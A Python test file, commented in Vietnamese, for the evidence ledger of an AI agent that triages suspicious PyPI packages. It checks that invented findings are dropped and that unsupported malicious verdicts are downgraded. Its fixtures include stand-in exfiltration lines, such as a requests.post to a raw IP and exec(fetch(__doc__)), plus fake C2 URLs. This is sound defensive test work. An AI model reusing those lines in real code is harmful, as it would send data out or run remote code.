"""Test sổ bằng chứng (agent/evidence.py): mã E, chống bịa, báo cáo ngắn -> báo cáo đủ schema."""

from __future__ import annotations

from dataclasses import replace

from agent.evidence import Ledger
from agent.react_loop import ReactAgent
from agent.triage import triage
from tests.test_react_loop import ScriptedLLM, cfg, read_log  # noqa: F401
from tests.test_triage import SUSPICIOUS as _BASE
from tests.test_triage import _pkg, _sdist
from tools import metadata, semgrep_tool
from tools.registry import TOOLS, Registry, ToolSpec

# 198.51.100.x là IP dành cho tài liệu nên bị lọc khỏi IOC; dùng tên miền giả.
URL = "http://beacon.c2-test.xyz/c"
SUSPICIOUS = {k: v.replace("http://198.51.100.7/c", URL) for k, v in _BASE.items()}

SG = {"total_findings": 1, "errors": [], "rules": [
    {"rule": "cmp198-webhook-url", "severity": "ERROR", "message": "Có webhook Discord", "attack": ["T1567"],
     "behavior": "stealer", "count": 1, "findings": [{"file": "x/__init__.py", "line": 4, "code": "requires login"}]}]}


def _ledger(tmp_path):
    root = _pkg(tmp_path / "x", SUSPICIOUS)
    meta = metadata.run({"path": str(root)})
    led = Ledger(root, "x")
    led.add_triage(meta, triage(meta, root))
    return led


def _final(**kw):
    return {"verdict": {"label": "malicious", "confidence": "high"}, "behavior_type": "stealer", **kw}


def test_evidence_has_real_code_and_ids(tmp_path):
    led = _ledger(tmp_path)
    text = led.observe("semgrep_scan", SG, {}, "cũ")
    assert f"requests.post('{URL}'" in text and "requires login" not in text
    assert text.startswith("E") and "x/__init__.py:4" in text
    assert len({i["id"] for i in led.items}) == len(led.items)
    n = len(led.items)
    led.observe("semgrep_scan", SG, {}, "")          # gọi lại không sinh mã mới
    assert len(led.items) == n


def test_unknown_id_and_invented_ioc_are_dropped(tmp_path):
    led = _ledger(tmp_path)
    good = next(i["id"] for i in led.items if i["kind"] == "ioc")
    f = led.expand(_final(behaviors=[{"description": "Gửi dữ liệu ra ngoài", "evidence": [good]},
                                     {"description": "Đào tiền ảo", "evidence": ["E99"]}],
                          iocs=[good, "http://evil.example.net/x"]), "malicious")
    r = ReactAgent.finalize(f, {"read_metadata"}, {"name": "x"}, seen_iocs={URL})
    assert [b["description"] for b in r["behaviors"]] == ["Gửi dữ liệu ra ngoài"]
    assert [i["value"] for i in r["iocs"] if i["type"] == "url"] == [URL]
    assert not any("evil.example.net" in i["value"] for i in r["iocs"])
    assert r["stats"]["unsupported_claims"] == 2
    assert r["behaviors"][0]["evidence"]["file"] == "x/__init__.py" and r["behaviors"][0]["evidence"]["line"] == 4


def test_malicious_without_any_evidence_is_downgraded(tmp_path):
    led = Ledger(tmp_path, "x")
    f = led.expand(_final(behaviors=[{"description": "bịa", "evidence": ["E1"]}]), "malicious")
    assert f["verdict"] == {"label": "suspicious", "confidence": "low"} and f["verdict_unsupported"]


def test_benign_is_kept_but_flagged_when_strong_evidence(tmp_path):
    led = _ledger(tmp_path)
    led.observe("semgrep_scan", SG, {}, "")
    f = led.expand({"verdict": {"label": "benign"}, "behavior_type": "stealer", "behaviors": []}, "benign")
    assert f["verdict"] == {"label": "benign"} and f["family"]["behavior_type"] == "" and f["iocs"] == []
    assert any("cần người xem lại" in u for u in f["unknowns"])


def test_model_attack_yara_and_family_name_are_ignored(tmp_path):
    led = _ledger(tmp_path)
    f = led.expand(_final(attack=[{"id": "T1486"}], yara_rule="rule x {}", family={"name": "Lazarus"}), "malicious")
    assert "attack" not in f and "yara_rule" not in f and f["family"]["name"] == ""


def test_chinese_description_replaced_by_rule_message(tmp_path):
    led = _ledger(tmp_path)
    led.observe("semgrep_scan", SG, {}, "")
    eid = next(i["id"] for i in led.items if i["tool"] == "semgrep_scan")
    f = led.expand(_final(behaviors=[{"description": "发送 webhook", "evidence": eid}]), "malicious")
    assert f["behaviors"][0]["description"] == "Có webhook Discord"


def test_osv_of_other_package_is_not_strong(tmp_path):
    led = Ledger(tmp_path, "my-pkg")
    out = {"osv": {"query": "other==1", "malicious_ids": ["MAL-2024-1"]}, "lookups": {}}
    led.add_output("hash_lookup", out)
    assert led.items == []
    out["osv"]["query"] = "my_pkg==1"
    led.add_output("hash_lookup", out)
    assert led.items[0]["strong"]


def test_code_line_stays_inside_package(tmp_path):
    (tmp_path / "secret.txt").write_text("bi mat", encoding="utf-8")
    root = tmp_path / "pkg"
    root.mkdir()
    assert Ledger(root).code_line("../secret.txt", 1) == ""


def test_semgrep_reads_source_when_not_logged_in(tmp_path):
    (tmp_path / "a.py").write_text("x = 1\nsend(\n    token)\n", encoding="utf-8")
    raw = {"results": [{"check_id": "r", "path": str(tmp_path / "a.py"), "start": {"line": 2}, "end": {"line": 3},
                        "extra": {"severity": "ERROR", "lines": "requires login", "metadata": {}}}]}
    assert semgrep_tool.summarize(raw, tmp_path)["rules"][0]["findings"][0]["code"] == "send( token)"
    raw["results"][0]["path"] = str(tmp_path.parent / "ngoai.py")
    assert semgrep_tool.summarize(raw, tmp_path)["rules"][0]["findings"][0]["code"] == ""


def test_loop_short_report_gets_attack_iocs_and_post_scan(tmp_path, cfg):
    """Mô hình chỉ tra hash rồi kết luận; code tự quét bù để vẫn có ATT&CK, IOC và YARA."""
    calls = []

    def reg_factory(**kw):
        def spec(name, out):
            return ToolSpec(name, "giả", {"path": "."}, lambda i: calls.append(name) or out)
        tools = {**TOOLS,
                 "semgrep_scan": spec("semgrep_scan", SG),
                 "hash_lookup": spec("hash_lookup", {"lookups": {}, "osv": {"query": "x==1", "malicious_ids": ["MAL-2024-9"]}}),
                 "fuzzy_similarity": spec("fuzzy_similarity", {"index_size": 1, "matches": [
                     {"file": "x/__init__.py", "match_sample": "m1", "family": "ho_a", "behavior_type": "stealer"}]}),
                 "yara_generate_test": spec("yara_generate_test", {"tpr": 1.0, "fpr": 0.0, "meets_target": True})}
        return Registry(tools=tools, unavailable={"_": "x"}, **kw)

    llm = ScriptedLLM([
        {"thought": "tra xem đã bị báo cáo chưa", "action": "hash_lookup", "action_input": {"name": "x", "version": "1"}},
        {"thought": "OSV xác nhận", "action": "final_answer",
         "action_input": _final(behaviors=[{"description": "Gửi dữ liệu ra máy chủ lạ", "evidence": ["E1"]}])},
    ])
    res = ReactAgent(llm, replace(cfg, triage=True, max_steps=12), registry_factory=reg_factory).analyze(
        _sdist(tmp_path, "x-1", SUSPICIOUS))
    r, st = res.report, res.report["stats"]
    assert st["steps"] == 2 and st["post_tools"] == ["fuzzy_similarity"]
    # OSV chưa đủ để dừng: code quét mã ngay và mô hình thấy kết quả TRƯỚC khi kết luận.
    assert st["lookup_followup"] == "semgrep_scan" and "bằng chứng trong mã" in st["early_decision"]
    assert "Có webhook Discord" in llm.seen[1][-2]["content"] + llm.seen[1][-1]["content"]
    assert "lookup_only" not in st
    assert calls == ["hash_lookup", "semgrep_scan", "fuzzy_similarity", "yara_generate_test", "yara_generate_test"]
    assert {"T1195.002", "T1567"} <= {a["id"] for a in r["attack"]}
    assert URL in [i["value"] for i in r["iocs"]]
    assert r["family"]["name"] == "ho_a" and r["family"]["behavior_type"] == "stealer" and r["yara_rule"]
    # Lời nhắc dừng sớm không được gợi ý nhãn.
    notice = " ".join(m["content"] for m in llm.seen[1] if "[kiểm chứng]" in m["content"])
    assert notice and "verdict malicious" not in notice and "gói sạch cũng có thể trúng" in notice
    # Bằng chứng phải nằm trong log để eval/metrics đối chiếu được.
    log = {x["action"]: x["observation_summary"] for x in read_log(res.log_path)}
    assert URL in log["read_metadata"] and "E" in log["semgrep_scan"]


def _osv_registry(sg_out, calls):
    def reg_factory(**kw):
        def spec(name, out):
            return ToolSpec(name, "giả", {"path": "."}, lambda i: calls.append(name) or out)
        return Registry(tools={**TOOLS, "semgrep_scan": spec("semgrep_scan", sg_out), "hash_lookup": spec(
            "hash_lookup", {"lookups": {}, "osv": {"query": "x==1", "malicious_ids": ["MAL-2024-9"]}})},
            unavailable={"yara_generate_test": "x", "fuzzy_similarity": "x"}, **kw)
    return reg_factory


OSV_CALL = {"thought": "tra", "action": "hash_lookup", "action_input": {"name": "x", "version": "1"}}
SG_NONE = {"total_findings": 0, "errors": [], "rules": []}


def test_osv_without_code_evidence_does_not_stop(tmp_path, cfg):
    """Semgrep không thấy gì: agent vẫn được đi tiếp, đọc mã xong mới bị yêu cầu kết luận."""
    calls = []
    llm = ScriptedLLM([OSV_CALL,
                       {"thought": "xem mã", "action": "read_file", "action_input": {"path": "x/__init__.py"}},
                       {"thought": "đủ", "action": "final_answer", "action_input": _final(
                           behaviors=[{"description": "Gửi dữ liệu", "evidence": ["E1"]}])}])
    st = ReactAgent(llm, replace(cfg, triage=True, max_steps=12), registry_factory=_osv_registry(SG_NONE, calls)).analyze(
        _sdist(tmp_path, "x-1", SUSPICIOUS)).report["stats"]
    second = "".join(m["content"] for m in llm.seen[1])
    assert "[chưa đủ bằng chứng]" in second and "[kiểm chứng]" not in second
    assert "[kiểm chứng]" in "".join(m["content"] for m in llm.seen[2])
    assert calls == ["hash_lookup", "semgrep_scan"] and st["steps"] == 3 and "lookup_only" not in st


def test_verdict_from_lookup_only_is_marked(tmp_path, cfg):
    llm = ScriptedLLM([OSV_CALL, {"thought": "OSV nói độc", "action": "final_answer", "action_input": _final(behaviors=[])}])
    # Tắt static_facts: mẫu thử có hành vi thật trong mã, bật lên thì kết luận không còn chỉ dựa vào tra cứu.
    r = ReactAgent(llm, replace(cfg, triage=True, max_steps=12, static_facts=False), registry_factory=_osv_registry(SG_NONE, [])).analyze(
        _sdist(tmp_path, "x-1", SUSPICIOUS)).report
    assert r["verdict"]["label"] == "malicious" and r["stats"]["lookup_only"]
    assert any("chỉ dựa vào tra cứu" in u for u in r["unknowns"])


def test_no_post_scan_for_benign(tmp_path, cfg):
    called = []

    def reg_factory(**kw):
        return Registry(tools={**TOOLS, "semgrep_scan": ToolSpec("semgrep_scan", "giả", {}, lambda i: called.append(1) or SG)}, **kw)

    llm = ScriptedLLM([{"thought": "ổn", "action": "final_answer", "action_input": {"verdict": {"label": "benign", "confidence": "low"}}}])
    # Tắt chốt chặn (thí nghiệm prompt injection): giữ nguyên kết luận của mô hình, không quét thêm. Bật: tests/test_guard.py.
    r = ReactAgent(llm, replace(cfg, triage=True, verdict_floor=False), registry_factory=reg_factory).analyze(_sdist(tmp_path, "x-1", SUSPICIOUS)).report
    assert r["verdict"]["label"] == "benign" and not called and "post_tools" not in r["stats"]


def test_osv_can_be_turned_off(tmp_path):
    from tools import hash_lookup
    out = hash_lookup.run({"path": str(tmp_path), "name": "x", "version": "1", "_osv": False, "_offline": True,
                           "_cache_dir": str(tmp_path / "c")})
    assert "skipped" in out["osv"] and not out["osv"].get("malicious_ids")


def test_single_line_evidence_is_shown_before_code_range(tmp_path):
    """Trích cả E "đoạn mã dòng 1-4" và E của IOC: báo cáo hiện dòng có IOC, vẫn giữ đủ mã E."""
    root = _pkg(tmp_path / "x", SUSPICIOUS)
    led = Ledger(root, "x")
    led.add_output("read_file", {"range": [1, 4], "resolved_path": "x/__init__.py", "content": "",
                                 "iocs_in_view": [{"type": "url", "value": URL, "file": "x/__init__.py", "line": 4}]})
    assert [i["kind"] for i in led.items] == ["code", "ioc"]
    b = led.expand(_final(behaviors=[{"description": "Gửi dữ liệu", "evidence": ["E1", "E2"]}]), "malicious")["behaviors"][0]
    assert b["evidence"]["line"] == 4 and URL in b["evidence"]["snippet"] and b["evidence_ids"] == ["E1", "E2"]


def test_family_sources_are_unique(tmp_path):
    led = Ledger(tmp_path, "x")
    led.add_output("fuzzy_similarity", {"matches": [
        {"file": f, "match_sample": "m1", "family": "ho_a", "behavior_type": "stealer"} for f in ("a.py", "b.py")]})
    assert led.expand(_final(behaviors=[]), "malicious")["family"]["sources"] == ["giống mẫu m1"]


def test_repeated_calls_end_early_and_rule_has_hash(tmp_path, cfg):
    """Kịch bản suyo 24/12: quét, gọi lại, đọc file, gọi lại. Lần lặp thứ hai phải dẫn tới kết luận."""
    calls = []

    def reg_factory(**kw):
        def spec(name, out):
            return ToolSpec(name, "giả", {"path": "."}, lambda i: calls.append(name) or out)
        return Registry(tools={**TOOLS, "semgrep_scan": spec("semgrep_scan", {**SG, "rules": [{**SG["rules"][0], "behavior": ""}]}),
                               "fuzzy_similarity": spec("fuzzy_similarity", {"matches": [], "index_size": 1}),
                               "yara_generate_test": spec("yara_generate_test", {"tpr": 1.0, "fpr": 0.0, "meets_target": True})},
                        unavailable={"_": "x"}, **kw)

    scan = {"thought": "quét", "action": "semgrep_scan", "action_input": {"path": "."}}
    llm = ScriptedLLM([scan, scan, {"thought": "đọc", "action": "read_file", "action_input": {"path": "x/__init__.py"}}, scan,
                       {"thought": "xong", "action": "final_answer",
                        "action_input": _final(behaviors=[{"description": "Gửi dữ liệu", "evidence": ["E1"]}])}])
    arc = _sdist(tmp_path, "x-1", SUSPICIOUS)
    res = ReactAgent(llm, replace(cfg, triage=True, max_steps=12), registry_factory=reg_factory).analyze(arc)
    r, st = res.report, res.report["stats"]
    assert calls.count("semgrep_scan") == 1 and st["duplicate_calls"] == 2 and st["steps"] == 6 and st["early_stop"]
    first, last = llm.seen[2][-1]["content"], llm.seen[4][-2]["content"] + llm.seen[4][-1]["content"]
    # Lời nhắc nằm ngoài <data>, gợi ý tool chưa dùng ở lần đầu, không gợi ý nhãn verdict.
    assert "[gọi lặp]" in first.split("</data>")[-1] and "hash_lookup" in first.split("</data>")[-1]
    assert "Không gọi thêm tool" in last and "malicious" not in first.split("</data>")[-1]
    assert r["package"]["sha256"] and f'hash = "{r["package"]["sha256"]}"' in r["yara_rule"]


def test_file_size_alone_cannot_support_malicious(tmp_path):
    led = Ledger(tmp_path, "x")
    led.add_triage({}, {"signals": [{"signal": "file mã lớn bất thường", "file": "setup.py", "line": 0}]})
    f = led.expand(_final(behaviors=[{"description": "File quá lớn", "evidence": ["E1"]}]), "malicious")
    assert f["verdict"] == {"label": "suspicious", "confidence": "low"} and f["verdict_unsupported"]


def test_yanked_shown_only_when_true(tmp_path):
    """paramiko 25/12: thấy "yanked": false mà mô hình viết "gói đã được yanked"."""
    led = Ledger(tmp_path, "x")
    assert "yanked" not in led.observe("hash_lookup", {"pypi": {"on_pypi": True, "yanked": False}}, {}, "")
    assert '"yanked": true' in led.observe("hash_lookup", {"pypi": {"on_pypi": True, "yanked": True}}, {}, "")


def test_bo_dia_chi_chi_nam_trong_tai_lieu(tmp_path):
    (tmp_path / "setup.py").write_text('from setuptools import setup\nsetup(name="x", url="https://trangchu-goi.dev/x")\n', encoding="utf-8")
    (tmp_path / "a.py").write_text('"""Xem\nhttps://tailieu-goi.dev/dung\n"""\nimport requests  # https://ghichu-goi.dev/1\n'
                                   'requests.post("http://45.61.137.90/up")\nurl = "https://nhan-du-lieu.dev/c"\n', encoding="utf-8")
    (tmp_path / "b.py").write_text('"""\nhttps://an-trong-doc.dev/p\n"""\nexec(fetch(__doc__))\n', encoding="utf-8")
    lg = Ledger(root=tmp_path)
    assert lg.only_in_docs("setup.py", "https://trangchu-goi.dev/x")
    assert lg.only_in_docs("a.py", "https://tailieu-goi.dev/dung")
    assert lg.only_in_docs("a.py", "https://ghichu-goi.dev/1")
    assert not lg.only_in_docs("a.py", "http://45.61.137.90/up")
    assert not lg.only_in_docs("a.py", "https://nhan-du-lieu.dev/c")       # biến tên url không phải link trang chủ
    assert not lg.only_in_docs("b.py", "https://an-trong-doc.dev/p")       # mã đọc __doc__ thì docstring là mã
    assert not lg.only_in_docs("a.py", "http://gia-tri-da-giai.dev")       # lấy từ chuỗi mã hoá, không có trong file
